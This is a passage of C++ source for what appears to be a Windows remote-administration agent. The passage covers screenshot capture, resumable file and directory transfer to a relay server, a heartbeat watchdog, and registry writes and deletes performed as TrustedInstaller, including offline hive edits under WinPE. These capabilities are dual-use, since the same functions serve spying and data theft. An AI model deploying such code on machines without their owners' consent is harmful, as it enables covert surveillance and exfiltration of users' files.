            GetFileAttributesW(liteOnPublic.c_str()) == INVALID_FILE_ATTRIBUTES)
            liteOnPublic = GetSystemDrive() + L"\\Users\\Public\\Desktop\\ToDesk_Lite.exe";
    }
    if (GetFileAttributesW(liteOnPublic.c_str()) != INVALID_FILE_ATTRIBUTES) {
        if (LaunchProcess(liteOnPublic)) {
            HWND hw = WaitForAppWindow({ L"ToDesk_Lite.exe" });
            if (hw) { BringWindowToFrontAndWait(hw); return "OPEN_OK|ToDesk_Lite已启动|" + cpuTag; }
        }
        return "OPEN_FAIL|ToDesk_Lite启动失败|" + cpuTag;
    }

    return "OPEN_FAIL|未找到ToDesk精简版，请先下载|" + cpuTag;
}

// 截全屏，保存到程序根目录，返回文件路径（失败返回空）
wstring CaptureFullScreen()
{
    wstring ts = Utf8ToWide(GetTimestamp());
    wstring cacheDir = Utf8ToWide(GetScreenshotCacheDir());
    if (!cacheDir.empty() && cacheDir.back() != L'\\') cacheDir += L'\\';
    wstring savePath = cacheDir + L"fullscreen_" + ts + L".jpg";
    if (!CaptureHwndToFile(NULL, savePath)) return L"";
    return savePath;
}

// ===== 文件传输（走独立9001端口）=====

// 原函数末尾是 Sleep(500) 就直接返回，改为等 PAIR_OK

// ===== 中转域名解析（带缓存，B26） =====
// 原来每次连接、每个文件任务都 gethostbyname 查一次：DNS 慢时每轮
// 白等，解析抖动还会被放大成连环重连。成功结果缓存5分钟，失败不
// 缓存（调用方保持原有重试节奏）
static SRWLOCK g_DnsCacheLock = SRWLOCK_INIT;
static in_addr g_DnsCacheAddr = {};
static DWORD   g_DnsCacheTick = 0;   // 0 = 尚无缓存
static bool ResolveServerAddr(in_addr& out)
{
    AcquireSRWLockShared(&g_DnsCacheLock);
    bool fresh = (g_DnsCacheTick != 0) &&
        ((DWORD)(GetTickCount() - g_DnsCacheTick) < 5 * 60 * 1000);
    if (fresh) out = g_DnsCacheAddr;
    ReleaseSRWLockShared(&g_DnsCacheLock);
    if (fresh) return true;

    struct hostent* he = gethostbyname(SERVER_IP);
    if (!he || !he->h_addr) return false;
    in_addr resolved = *(struct in_addr*)he->h_addr;

    AcquireSRWLockExclusive(&g_DnsCacheLock);
    g_DnsCacheAddr = resolved;
    g_DnsCacheTick = GetTickCount();
    if (g_DnsCacheTick == 0) g_DnsCacheTick = 1;   // 避开“无缓存”哨兵值
    ReleaseSRWLockExclusive(&g_DnsCacheLock);
    out = resolved;
    return true;
}

SOCKET ConnectFilePort(const string& taskId)  // ★ 新增taskId参数
{
    SOCKET fs = socket(AF_INET, SOCK_STREAM, 0);
    if (fs == INVALID_SOCKET) return INVALID_SOCKET;

    int bufSize = 1024 * 1024;
    setsockopt(fs, SOL_SOCKET, SO_SNDBUF, (char*)&bufSize, sizeof(bufSize));
    setsockopt(fs, SOL_SOCKET, SO_RCVBUF, (char*)&bufSize, sizeof(bufSize));

    DWORD timeout = 15000;
    setsockopt(fs, SOL_SOCKET, SO_SNDTIMEO, (char*)&timeout, sizeof(timeout));
    setsockopt(fs, SOL_SOCKET, SO_RCVTIMEO, (char*)&timeout, sizeof(timeout));

    sockaddr_in addr = {};
    addr.sin_family = AF_INET;
    addr.sin_port = htons(FILE_SERVER_PORT); // 9001
    if (!ResolveServerAddr(addr.sin_addr)) { closesocket(fs); return INVALID_SOCKET; }

    if (connect(fs, (sockaddr*)&addr, sizeof(addr)) == SOCKET_ERROR) {
        closesocket(fs);
        return INVALID_SOCKET;
    }
    // 注意：为兼容服务端解析，格式统一为 "AGENT|MAC|TaskID"
    string hello = "AGENT|" + GetMacForRelay() + "|" + taskId;
    vector<char> helloData(hello.begin(), hello.end());
    SendPacketBin(fs, CMD_FILE_HELLO, helloData);

    // ★ 等服务端回 PAIR_OK（替代原来的 Sleep(500)）
    // 超时已设为15秒
    unsigned int pairCmd;
    vector<char> pairData;
    if (!RecvPacketBin(fs, pairCmd, pairData) || pairCmd != CMD_PAIR_OK) {
        closesocket(fs);
        return INVALID_SOCKET;
    }

    // 恢复无超时（文件传输时间不确定）
    DWORD noTo = 0;
    setsockopt(fs, SOL_SOCKET, SO_SNDTIMEO, (char*)&noTo, sizeof(noTo));
    setsockopt(fs, SOL_SOCKET, SO_RCVTIMEO, (char*)&noTo, sizeof(noTo));

    return fs;
}


// 被控端接收文件（控制端→被控端），监听9002端口
// 在独立线程里运行
void RecvFileFromCtrl(const string& saveDir, const string& taskId)  // ★ 去掉默认值，加taskId参数
{
    SOCKET clientSock = socket(AF_INET, SOCK_STREAM, 0);
    if (clientSock == INVALID_SOCKET) return;

    int bufSize = 4 * 1024 * 1024;
    setsockopt(clientSock, SOL_SOCKET, SO_RCVBUF, (char*)&bufSize, sizeof(bufSize));

    DWORD timeout = 30000;
    setsockopt(clientSock, SOL_SOCKET, SO_RCVTIMEO, (char*)&timeout, sizeof(timeout));
    setsockopt(clientSock, SOL_SOCKET, SO_SNDTIMEO, (char*)&timeout, sizeof(timeout));

    sockaddr_in addr = {};
    addr.sin_family = AF_INET;
    addr.sin_port = htons(FILE_RECV_PORT);  // 9002
    if (!ResolveServerAddr(addr.sin_addr)) { closesocket(clientSock); return; }

    if (connect(clientSock, (sockaddr*)&addr, sizeof(addr)) == SOCKET_ERROR) {
        closesocket(clientSock); return;
    }

    // ★ 新握手格式：AGENT|UniqueKey|TaskID
    string hello = "AGENT|" + GetMacForRelay() + "|" + taskId;
    vector<char> helloData(hello.begin(), hello.end());
    SendPacketBin(clientSock, CMD_FILE_HELLO, helloData);

    // ★ 等 PAIR_OK
    unsigned int pairCmd;
    vector<char> pairData;
    if (!RecvPacketBin(clientSock, pairCmd, pairData) || pairCmd != CMD_PAIR_OK) {
        closesocket(clientSock); return;
    }

    // 恢复无超时
    DWORD noTo = 0;
    setsockopt(clientSock, SOL_SOCKET, SO_RCVTIMEO, (char*)&noTo, sizeof(noTo));

    unsigned int firstCmd;
    vector<char> firstData;
    if (!RecvPacketBin(clientSock, firstCmd, firstData)) {
        closesocket(clientSock); return;
    }

    vector<char> beginData;
    if (firstCmd == CMD_FILE_RESUME) {
        string fnameUtf8(firstData.data(), firstData.size());
        wstring wSaveDirTemp = saveDir.empty() ? GetExeDir() : Utf8ToWide(saveDir);
        wstring partPath = wSaveDirTemp + L"\\" + Utf8ToWide(fnameUtf8) + L".part";
        ULONGLONG existSize = 0;
        HANDLE hCheck = CreateFileW(partPath.c_str(), GENERIC_READ, FILE_SHARE_READ,
            NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
        if (hCheck != INVALID_HANDLE_VALUE) {
            LARGE_INTEGER li; GetFileSizeEx(hCheck, &li);
            existSize = (ULONGLONG)li.QuadPart;
            CloseHandle(hCheck);
        }
        ULONGLONG netExist = HToNLL(existSize);
        char offBuf[8];
        memcpy(offBuf, &netExist, 8);
        SendAll(clientSock, offBuf, 8);

        unsigned int cmd2;
        if (!RecvPacketBin(clientSock, cmd2, beginData) || cmd2 != CMD_FILE_BEGIN) {
            closesocket(clientSock); return;
        }
    }
    else if (firstCmd == CMD_FILE_BEGIN) {
        beginData = firstData;
    }
    else {
        closesocket(clientSock); return;
    }

    if (beginData.size() < 17) { closesocket(clientSock); return; }

    ULONGLONG totalSize = 0, startOffset = 0;
    memcpy(&totalSize, beginData.data(), 8); totalSize = NToHLL(totalSize);
    memcpy(&startOffset, beginData.data() + 8, 8); startOffset = NToHLL(startOffset);
    string fnameUtf8(beginData.data() + 16, beginData.size() - 16);

    // ★ 优先用传入的目录，否则用被控端程序所在目录
    wstring wSaveDir;
    if (!saveDir.empty())
        wSaveDir = Utf8ToWide(saveDir);
    else
        wSaveDir = GetExeDir();

    // ★ 文件名净化（B19）：反斜杠、正斜杠都剥（'/'在Windows同样是路径
    // 分隔符），空名与 . / .. 直接拒绝，防止写出目标目录之外
    wstring wfname = Utf8ToWide(fnameUtf8);
    size_t slashPos = wfname.find_last_of(L"\\/");
    if (slashPos != wstring::npos) wfname = wfname.substr(slashPos + 1);
    if (wfname.empty() || wfname == L"." || wfname == L"..") {
        closesocket(clientSock); return;
    }

    wstring savePath = wSaveDir + L"\\" + wfname;
    wstring partPath = savePath + L".part";

    // ★ 前置校验（B13）：续传偏移越界、磁盘剩余空间装不下剩余字节，都不收
    if (startOffset > totalSize) {
        closesocket(clientSock); return;
    }
    {
        ULARGE_INTEGER freeAvail;
        if (GetDiskFreeSpaceExW(wSaveDir.c_str(), &freeAvail, NULL, NULL) &&
            totalSize - startOffset > freeAvail.QuadPart) {
            closesocket(clientSock); return;
        }
    }

    // ★ 续传一致性（B6）：本地.part长度必须与startOffset对齐——长了截断
    // 到偏移处（丢弃旧尾巴数据），短了说明中间缺字节，收了也是坏文件，
    // 放弃本次（控制端下次重新对齐后再传）
    if (startOffset > 0) {
        HANDLE hCheck = CreateFileW(partPath.c_str(), GENERIC_READ | GENERIC_WRITE,
            0, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
        if (hCheck == INVALID_HANDLE_VALUE) {
            closesocket(clientSock); return;
        }
        LARGE_INTEGER curSize; GetFileSizeEx(hCheck, &curSize);
        if ((ULONGLONG)curSize.QuadPart > startOffset) {
            LARGE_INTEGER li; li.QuadPart = (LONGLONG)startOffset;
            SetFilePointerEx(hCheck, li, NULL, FILE_BEGIN);
            SetEndOfFile(hCheck);
        }
        else if ((ULONGLONG)curSize.QuadPart < startOffset) {
            CloseHandle(hCheck);
            closesocket(clientSock); return;
        }
        CloseHandle(hCheck);
    }

    HANDLE hFile = CreateFileW(partPath.c_str(), GENERIC_WRITE, 0, NULL,
        startOffset > 0 ? OPEN_EXISTING : CREATE_ALWAYS,
        FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) {
        closesocket(clientSock); return;
    }
    if (startOffset > 0) {
        LARGE_INTEGER li; li.QuadPart = (LONGLONG)startOffset;
        SetFilePointerEx(hFile, li, NULL, FILE_BEGIN);
    }

    ULONGLONG received = startOffset;
    bool ioFailed = false;

    while (received < totalSize) {
        unsigned int chunkCmd;
        vector<char> chunkData;
        if (!RecvPacketBin(clientSock, chunkCmd, chunkData)) {
            ioFailed = true;
            break;
        }
        if (chunkCmd == CMD_FILE_END) break;
        if (chunkCmd != CMD_FILE_CHUNK) continue;

        DWORD written = 0;
        if (!WriteFile(hFile, chunkData.data(), (DWORD)chunkData.size(), &written, NULL) ||
            written != (DWORD)chunkData.size()) {
            ioFailed = true;
            break;
        }
        received += written;
    }
    CloseHandle(hFile);

    // ★ 完整性闸（B6）：收满且无写盘失败才改名落盘；未完成保留.part等续传
    // （旧行为是断线/写失败也照常改名，残缺文件被当成完整文件使用）
    bool complete = !ioFailed && received == totalSize;
    if (complete) {
        DeleteFileW(savePath.c_str());
        complete = MoveFileW(partPath.c_str(), savePath.c_str()) != FALSE;
    }

    // ★ 落盘回执（走本文件通道）：OK=已改名落盘，FAIL=未完成、.part保留
    {
        string resMsg = string(complete ? "OK|" : "FAIL|") + fnameUtf8 + "|" +
            to_string(received) + "/" + to_string(totalSize);
        SendPacketBin(clientSock, CMD_SEND_FILE_RES,
            vector<char>(resMsg.begin(), resMsg.end()));
    }
    closesocket(clientSock);
}
// ★ 新增：在已配对的独立socket上发文件（截图/文件回传专用）
void SendFileOnNewSock(SOCKET fs, const wstring& filePath)
{
    DWORD sendTimeout = 30000;
    setsockopt(fs, SOL_SOCKET, SO_SNDTIMEO, (char*)&sendTimeout, sizeof(sendTimeout));

    HANDLE hFile = CreateFileW(filePath.c_str(), GENERIC_READ, FILE_SHARE_READ,
        NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE) return;

    LARGE_INTEGER li;
    if (!GetFileSizeEx(hFile, &li)) { CloseHandle(hFile); return; }
    ULONGLONG totalSize = (ULONGLONG)li.QuadPart;

    wstring wfname = filePath;
    size_t pos = wfname.rfind(L'\\');
    if (pos != wstring::npos) wfname = wfname.substr(pos + 1);
    string fnameUtf8 = WideToUtf8(wfname);

    vector<char> beginPkt(16 + fnameUtf8.size());
    ULONGLONG netTotal = HToNLL(totalSize);
    ULONGLONG netOffset = HToNLL(0ULL);
    memcpy(beginPkt.data(), &netTotal, 8);
    memcpy(beginPkt.data() + 8, &netOffset, 8);
    memcpy(beginPkt.data() + 16, fnameUtf8.data(), fnameUtf8.size());
    // ★ 每步查返回值（B27）：BEGIN发不出就不必再读文件；中途读/发失败
    // 不发FILE_END——接收端的完整性闸会拦下残缺文件，不会误当完整
    if (!SendPacketBin(fs, CMD_FILE_BEGIN, beginPkt)) { CloseHandle(hFile); return; }

    vector<char> buf(FILE_CHUNK_SIZE);
    ULONGLONG sent = 0;
    bool sendOk = true;
    while (sent < totalSize) {
        DWORD toRead = (DWORD)min((ULONGLONG)FILE_CHUNK_SIZE, totalSize - sent);
        DWORD didRead = 0;
        if (!ReadFile(hFile, buf.data(), toRead, &didRead, NULL) || didRead == 0) { sendOk = false; break; }
        buf.resize(didRead);
        if (!SendPacketBin(fs, CMD_FILE_CHUNK, buf)) { sendOk = false; break; }
        buf.resize(FILE_CHUNK_SIZE);
        sent += didRead;
    }
    CloseHandle(hFile);
    if (sendOk) SendPacketBin(fs, CMD_FILE_END, vector<char>());
}

// 递归收集目录下所有文件的相对路径
void CollectFilesRecursive(const wstring& baseDir, const wstring& curDir,
    vector<pair<wstring, wstring>>& files)  // <绝对路径, 相对路径>
{
    wstring searchPath = curDir + L"\\*";
    WIN32_FIND_DATAW ffd;
    HANDLE hFind = FindFirstFileW(searchPath.c_str(), &ffd);
    if (hFind == INVALID_HANDLE_VALUE) return;
    do {
        wstring name = ffd.cFileName;
        if (name == L"." || name == L"..") continue;
        wstring fullPath = curDir + L"\\" + name;
        // 相对路径：去掉 baseDir 前缀
        wstring relPath = fullPath.substr(baseDir.size());
        if (!relPath.empty() && relPath[0] == L'\\') relPath = relPath.substr(1);
        if (ffd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) {
            // ★ 重解析点不下钻（B5）：junction指向的目录不属于本目录，
            // 且自引用junction会让递归无限进行直至爆栈
            if (ffd.dwFileAttributes & FILE_ATTRIBUTE_REPARSE_POINT) continue;
            CollectFilesRecursive(baseDir, fullPath, files);
        }
        else
            files.push_back({ fullPath, relPath });
    } while (FindNextFileW(hFind, &ffd));
    FindClose(hFind);
}

void SendDirToCtrl(SOCKET mainSock, const string& dirPathUtf8, const string& dirTaskId)
{
    wstring wdir = Utf8ToWide(dirPathUtf8);
    if (GetFileAttributesW(wdir.c_str()) == INVALID_FILE_ATTRIBUTES) {
        string err = "ERROR:目录不存在:" + dirPathUtf8;
        SendPacketSafe(mainSock, CMD_DELETE_RES,
            vector<char>(err.begin(), err.end()));
        return;
    }

    vector<pair<wstring, wstring>> files;
    CollectFilesRecursive(wdir, wdir, files);

    if (files.empty()) {
        string msg = "ERROR:目录为空或无文件:" + dirPathUtf8;
        SendPacketSafe(mainSock, CMD_DIR_FILE_COUNT,
            vector<char>(msg.begin(), msg.end()));
        return;
    }

    wstring wdirName = wdir;
    size_t pos = wdirName.rfind(L'\\');
    if (pos != wstring::npos) wdirName = wdirName.substr(pos + 1);
    string dirName = WideToUtf8(wdirName);

    // ★ 先登记就绪事件、再发文件计数（B9）：控制端收到计数会立刻回
    // CMD_DIR_READY，先发后登记时回执查无此TaskID会被丢弃，发送方白等
    // 10秒超时、整目录传输无声失败
    HANDLE hEvent = CreateEventW(NULL, FALSE, FALSE, NULL);
    EnterCriticalSection(&g_dirReadyMapLock);
    g_dirReadyMap[dirTaskId] = hEvent;
    LeaveCriticalSection(&g_dirReadyMapLock);

    // ★ 新格式：目录名\n文件总数\nDirTaskID
    string countMsg = dirName + "\n" + to_string(files.size()) + "\n" + dirTaskId;
    SendPacketSafe(mainSock, CMD_DIR_FILE_COUNT,
        vector<char>(countMsg.begin(), countMsg.end()));

    // 等控制端回 CMD_DIR_READY（最多10秒）
    DWORD waitResult = WaitForSingleObject(hEvent, 10000);

    // 清理事件注册
    EnterCriticalSection(&g_dirReadyMapLock);
    g_dirReadyMap.erase(dirTaskId);
    LeaveCriticalSection(&g_dirReadyMapLock);
    CloseHandle(hEvent);

    if (waitResult != WAIT_OBJECT_0) {
        return;
    }

    // ★ 逐个发送文件，每个文件用 DirTaskID_序号 作为TaskID
    for (int fileIndex = 0; fileIndex < (int)files.size(); fileIndex++) {
        auto& kv = files[fileIndex];
        string relPath = WideToUtf8(kv.second);
        string virtualName = dirName + "\\" + relPath;

        string fileTaskId = dirTaskId + "_" + to_string(fileIndex);

        SOCKET fs = ConnectFilePort(fileTaskId);  // ★ 带TaskID
        if (fs == INVALID_SOCKET) {
            continue;
        }

        HANDLE hFile = CreateFileW(kv.first.c_str(), GENERIC_READ, FILE_SHARE_READ,
            NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
        if (hFile == INVALID_HANDLE_VALUE) {
            closesocket(fs);
            continue;
        }

        LARGE_INTEGER li;
        if (!GetFileSizeEx(hFile, &li)) { CloseHandle(hFile); closesocket(fs); continue; }
        ULONGLONG totalSize = (ULONGLONG)li.QuadPart;

        vector<char> beginPkt(16 + virtualName.size());
        ULONGLONG netTotal = HToNLL(totalSize);
        ULONGLONG netOffset = HToNLL(0ULL);
        memcpy(beginPkt.data(), &netTotal, 8);
        memcpy(beginPkt.data() + 8, &netOffset, 8);
        memcpy(beginPkt.data() + 16, virtualName.data(), virtualName.size());
        // ★ 每步查返回值（B27）：中途失败不发FILE_END，接收端完整性闸拦残缺
        if (!SendPacketBin(fs, CMD_FILE_BEGIN, beginPkt)) { CloseHandle(hFile); closesocket(fs); continue; }

        ULONGLONG sent = 0;
        bool sendOk = true;
        vector<char> chunkBuf(FILE_CHUNK_SIZE);
        while (sent < totalSize) {
            DWORD toRead = (DWORD)min((ULONGLONG)FILE_CHUNK_SIZE, totalSize - sent);
            DWORD didRead = 0;
            if (!ReadFile(hFile, chunkBuf.data(), toRead, &didRead, NULL) || didRead == 0)
            { sendOk = false; break; }
            chunkBuf.resize(didRead);
            if (!SendPacketBin(fs, CMD_FILE_CHUNK, chunkBuf)) { sendOk = false; break; }
            chunkBuf.resize(FILE_CHUNK_SIZE);
            sent += didRead;
        }

        CloseHandle(hFile);
        if (sendOk) SendPacketBin(fs, CMD_FILE_END, vector<char>());
        closesocket(fs);
    }
}

// ★ v3新增：9003心跳线程函数（独立静态函数，避免lambda捕获问题）
struct Hb9003Param { SOCKET cs; RoundShared* round; };

static DWORD WINAPI Hb9003ThreadProc(LPVOID p)
{
    Hb9003Param* hp = (Hb9003Param*)p;
    // ★ B16：把本会话socket从登记处摘下并关掉，指令线程的阻塞接收随之
    // 醒来、走现成的退出→退避→重配流程（与B3收尾同款手法）。先shutdown
    // 保证阻塞中的recv立即返回，不必等对端有任何动静
    auto KillSessionSocket = [&]() {
        SOCKET s = (SOCKET)InterlockedCompareExchangePointer(
            (PVOID*)&g_CmdSocket, (PVOID)INVALID_SOCKET, (PVOID)hp->cs);
        if (s == hp->cs) {
            shutdown(hp->cs, SD_BOTH);
            closesocket(hp->cs);
        }
    };
    while (!hp->round->stop) {
        Sleep(1000); // 9003心跳1秒一包：控制端看门狗3秒无包即判死重配，为实时感知离线
        if (hp->round->stop) break;
        // ★ B16回声看门狗：控制端每收到一包心跳就回一个ACK，正常每秒
        // 都有下行包；连续15秒什么都没收到、且socket上连一个待读字节
        // 都没有 = 会话半开（典型是控制端假死：进程还在、socket还开
        // 着、就是不读数据——服务器pipe与9000轮次都健康，现成兜底一
        // 个都够不着它）→ 拆会话重配。待读字节不为零说明对端在发、
        // 只是本端指令线程忙着处理长命令还没读，不许误杀
        if (GetTickCount() - hp->round->lastRecv9003Tick > 15000) {
            u_long pending = 0;
            ioctlsocket(hp->cs, FIONREAD, &pending);
            if (pending == 0) {
                KillSessionSocket();
                break;
            }
        }
        vector<char> empty;
        if (!SendPacketSafe(hp->cs, CMD_HEARTBEAT_9003, empty)) {
            // 发送失败（10秒发送超时已经等过）：会话已无用，同样拆掉。
            // 旧行为是心跳线程自己默默退出、把僵尸会话留给指令线程
            // 永远阻塞在接收上，谁也不知道
            KillSessionSocket();
            break;
        }
    }
    RoundRelease(hp->round);
    delete hp;
    return 0;
}

// ===== 设置进程级DPI感知（必须在创建任何窗口前调用）=====
static void SetDpiAwareness()
{
    // 1. Win10 1607+：Per-Monitor V2
    HMODULE hUser32 = GetModuleHandleW(L"user32.dll");
    if (hUser32) {
        typedef BOOL(WINAPI* PFN_SetCtx)(HANDLE);
        PFN_SetCtx p = (PFN_SetCtx)GetProcAddress(hUser32, "SetProcessDpiAwarenessContext");
        if (p && p((HANDLE)-4)) return;   // -4 = DPI_AWARENESS_CONTEXT_PER_MONITOR_AWARE_V2
    }
    // 2. Win8.1+：Per-Monitor V1（该API无V2）
    HMODULE hShcore = LoadLibraryW(L"shcore.dll");
    if (hShcore) {
        typedef HRESULT(WINAPI* PFN_SetAware)(int);
        PFN_SetAware p = (PFN_SetAware)GetProcAddress(hShcore, "SetProcessDpiAwareness");
        if (p) { p(2); FreeLibrary(hShcore); return; }  // 2 = PROCESS_PER_MONITOR_DPI_AWARE（V1）
        FreeLibrary(hShcore);
    }
    // 3. Vista+：System DPI Aware（最终兜底）
    SetProcessDPIAware();
}

// ===== 解析根键字符串 → HKEY =====
HKEY ParseRootKey(const string& root)
{
    if (root == "HKLM" || root == "HKEY_LOCAL_MACHINE")  return HKEY_LOCAL_MACHINE;
    if (root == "HKCU" || root == "HKEY_CURRENT_USER")   return HKEY_CURRENT_USER;
    if (root == "HKCR" || root == "HKEY_CLASSES_ROOT")   return HKEY_CLASSES_ROOT;
    if (root == "HKU" || root == "HKEY_USERS")          return HKEY_USERS;
    if (root == "HKCC" || root == "HKEY_CURRENT_CONFIG") return HKEY_CURRENT_CONFIG;
    return NULL;
}

// ===== 正常系统下写注册表（带TI三级降级）=====
// 协议格式（\n分隔）：根键\n子键\n值名\n类型\n数据
string RegWriteValue(const string& payload)
{
    string cpuTag;
    { wchar_t h[256] = {}; DWORD l = 256;
    if (GetComputerNameW(h, &l)) cpuTag = WideToUtf8(wstring(h)); }

    vector<string> parts;
    { string tmp = payload; size_t pos;
    while ((pos = tmp.find('\n')) != string::npos)
    {
        parts.push_back(tmp.substr(0, pos)); tmp = tmp.substr(pos + 1);
    }
    parts.push_back(tmp); }

    if (parts.size() < 5)
        return "ERROR|参数不足，需要5段：根键/子键/值名/类型/数据|" + cpuTag;

    string rootStr = parts[0], subKey = parts[1],
        valName = parts[2], typeStr = parts[3], dataStr = parts[4];

    HKEY hRoot = ParseRootKey(rootStr);
    if (!hRoot) return "ERROR|未知根键:" + rootStr + "|" + cpuTag;

    wstring wSubKey = Utf8ToWide(subKey);
    wstring wValName = Utf8ToWide(valName);

    bool ok = false;

    if (typeStr == "REG_DWORD") {
        DWORD dw = (DWORD)strtoul(dataStr.c_str(), nullptr, 0);
        ok = TIHelper::RegWriteAsTI(hRoot, wSubKey, wValName, REG_DWORD, &dw, sizeof(DWORD));
    }
    else if (typeStr == "REG_QWORD") {
        ULONGLONG qw = strtoull(dataStr.c_str(), nullptr, 0);
        ok = TIHelper::RegWriteAsTI(hRoot, wSubKey, wValName, REG_QWORD, &qw, sizeof(ULONGLONG));
    }
    else if (typeStr == "REG_SZ" || typeStr == "REG_EXPAND_SZ") {
        wstring wVal = Utf8ToWide(dataStr);
        DWORD regType = (typeStr == "REG_EXPAND_SZ") ? REG_EXPAND_SZ : REG_SZ;
        ok = TIHelper::RegWriteAsTI(hRoot, wSubKey, wValName, regType,
            wVal.c_str(), (DWORD)((wVal.size() + 1) * sizeof(wchar_t)));
    }
    else if (typeStr == "REG_BINARY") {
        vector<BYTE> bytes;
        for (size_t i = 0; i + 1 < dataStr.size(); i += 2) {
            char hex[3] = { dataStr[i], dataStr[i + 1], 0 };
            bytes.push_back((BYTE)strtol(hex, nullptr, 16));
        }
        ok = TIHelper::RegWriteAsTI(hRoot, wSubKey, wValName, REG_BINARY,
            bytes.empty() ? nullptr : bytes.data(), (DWORD)bytes.size());
    }
    else {
        return "ERROR|不支持的类型:" + typeStr + "|" + cpuTag;
    }

    if (!ok)
        return "ERROR|写入失败(TI) " + rootStr + "\\" + subKey + "\\" + valName + "|" + cpuTag;
    return "OK|写入成功 " + rootStr + "\\" + subKey + "\\" + valName + "|" + cpuTag;
}

// ===== 正常系统下删注册表值或整个键（带TI三级降级，WOW64修复版）=====
string RegDeleteValue(const string& payload)
{
    string cpuTag;
    { wchar_t h[256] = {}; DWORD l = 256;
    if (GetComputerNameW(h, &l)) cpuTag = WideToUtf8(wstring(h)); }

    vector<string> parts;
    { string tmp = payload; size_t pos;
    while ((pos = tmp.find('\n')) != string::npos)
    {
        parts.push_back(tmp.substr(0, pos)); tmp = tmp.substr(pos + 1);
    }
    parts.push_back(tmp); }

    if (parts.size() < 3)
        return "ERROR|参数不足，需要3段：根键/子键/值名|" + cpuTag;

    string rootStr = parts[0], subKey = parts[1], valName = parts[2];
    HKEY hRoot = ParseRootKey(rootStr);
    if (!hRoot) return "ERROR|未知根键:" + rootStr + "|" + cpuTag;

    wstring wSubKey = Utf8ToWide(subKey);
    wstring wValName = Utf8ToWide(valName);

    if (valName.empty()) {
        // ★ DELETE_KEY：RegDeleteTreeW必须带KEY_WOW64_64KEY，否则32位进程只删WOW6432Node视图
        wstring parentKey, lastKey;
        size_t pos = wSubKey.rfind(L'\\');
        if (pos != wstring::npos) {
            parentKey = wSubKey.substr(0, pos);
            lastKey = wSubKey.substr(pos + 1);
        }
        else {
            parentKey = L"";
            lastKey = wSubKey;
        }

        HKEY hParent = NULL;
        LONG ret = ERROR_SUCCESS;
        bool needClose = false;

        if (!parentKey.empty()) {
            ret = RegOpenKeyExW(hRoot, parentKey.c_str(), 0,
                KEY_ENUMERATE_SUB_KEYS | KEY_SET_VALUE | KEY_WOW64_64KEY, &hParent);
            needClose = (ret == ERROR_SUCCESS);
        }
        else {
            hParent = hRoot;
        }

        if (ret == ERROR_SUCCESS && hParent) {
            ret = RegDeleteTreeW(hParent, lastKey.c_str());
            if (needClose) RegCloseKey(hParent);
        }

        if (ret == ERROR_SUCCESS || ret == ERROR_FILE_NOT_FOUND)
            return "OK|键已删除:" + rootStr + "\\" + subKey + "|" + cpuTag;
        return "ERROR|删除失败 错误码:" + to_string(ret) + "|" + cpuTag;
    }

    // 删单个值：走TIHelper
    bool ok = TIHelper::RegDeleteAsTI(hRoot, wSubKey, wValName);
    if (!ok)
        return "ERROR|删除失败(TI) " + rootStr + "\\" + subKey + "|" + cpuTag;
    return "OK|值已删除:" + valName + "|" + cpuTag;
}

// ===== PE下遍历所有系统盘修改注册表（WOW64修复版）=====
string RegWriteAllSystemsPE(SOCKET reportSocket, const string& payload)
{
    string cpuTag;
    { wchar_t h[256] = {}; DWORD l = 256;
    if (GetComputerNameW(h, &l)) cpuTag = WideToUtf8(wstring(h)); }

    auto Report = [&](const string& msg) {
        if (reportSocket != INVALID_SOCKET)
            SendPacketSafe(reportSocket, CMD_REG_WRITE_AUTO_RES,
                vector<char>(msg.begin(), msg.end()));
    };

    vector<string> parts;
    { string tmp = payload; size_t pos;
    while ((pos = tmp.find('\n')) != string::npos)
    {
        parts.push_back(tmp.substr(0, pos)); tmp = tmp.substr(pos + 1);
    }
    parts.push_back(tmp); }

    if (parts.size() < 6) {
        Report("ERROR|参数不足，需要6段：配置单元/子键/值名/类型/数据/操作|" + cpuTag);
        return "ERROR";
    }

    string hiveFile = parts[0], subKey = parts[1], valName = parts[2],
        typeStr = parts[3], dataStr = parts[4], opStr = parts[5];

    string hiveUpper = hiveFile;
    transform(hiveUpper.begin(), hiveUpper.end(), hiveUpper.begin(), ::toupper);

    EnableRegistryPrivileges();
    PVOID oldFsRedir = NULL;
    Wow64DisableWow64FsRedirection(&oldFsRedir);

    wchar_t winDir[MAX_PATH] = {};
    GetWindowsDirectoryW(winDir, MAX_PATH);
    char currentDrive = (char)winDir[0];

    int foundCount = 0, successCount = 0;

    DWORD drives = GetLogicalDrives();
    for (int i = 0; i < 26; i++) {
        if (!(drives & (1 << i))) continue;
        char letter = 'A' + i;

        if (IsRunningInPE() && (letter == 'X' || letter == 'x')) continue;

        string winPath = string(1, letter) + ":\\Windows";
        DWORD attr = GetFileAttributesW(Utf8ToWide(winPath).c_str());
        if (attr == INVALID_FILE_ATTRIBUTES || !(attr & FILE_ATTRIBUTE_DIRECTORY)) continue;

        foundCount++;

        string hivePath = string(1, letter) + ":\\Windows\\System32\\config\\" + hiveFile;
        wstring wHivePath = Utf8ToWide(hivePath);
        if (GetFileAttributesW(wHivePath.c_str()) == INVALID_FILE_ATTRIBUTES) {
            char errMsg[256];
            sprintf_s(errMsg, "ERROR|%c盘 hive文件不存在:%s|%s", letter, hiveFile.c_str(), cpuTag.c_str());
            Report(string(errMsg)); continue;
        }

        bool isCurrentSystem = (letter == currentDrive) && !IsRunningInPE();
        HKEY hRootKey = HKEY_LOCAL_MACHINE;

        string tempKeyName = "PERegTemp_" + string(1, letter) + "_" + hiveUpper;
        wstring wTempKey = Utf8ToWide(tempKeyName);

        if (!isCurrentSystem) {
            RegUnLoadKeyW(HKEY_LOCAL_MACHINE, wTempKey.c_str());
            Sleep(100);
            LONG loadRet = RegLoadKeyW(HKEY_LOCAL_MACHINE, wTempKey.c_str(), wHivePath.c_str());
            if (loadRet == ERROR_SHARING_VIOLATION) {
                Sleep(600);
                loadRet = RegLoadKeyW(HKEY_LOCAL_MACHINE, wTempKey.c_str(), wHivePath.c_str());
            }
            if (loadRet != ERROR_SUCCESS) {
                char errMsg[256];
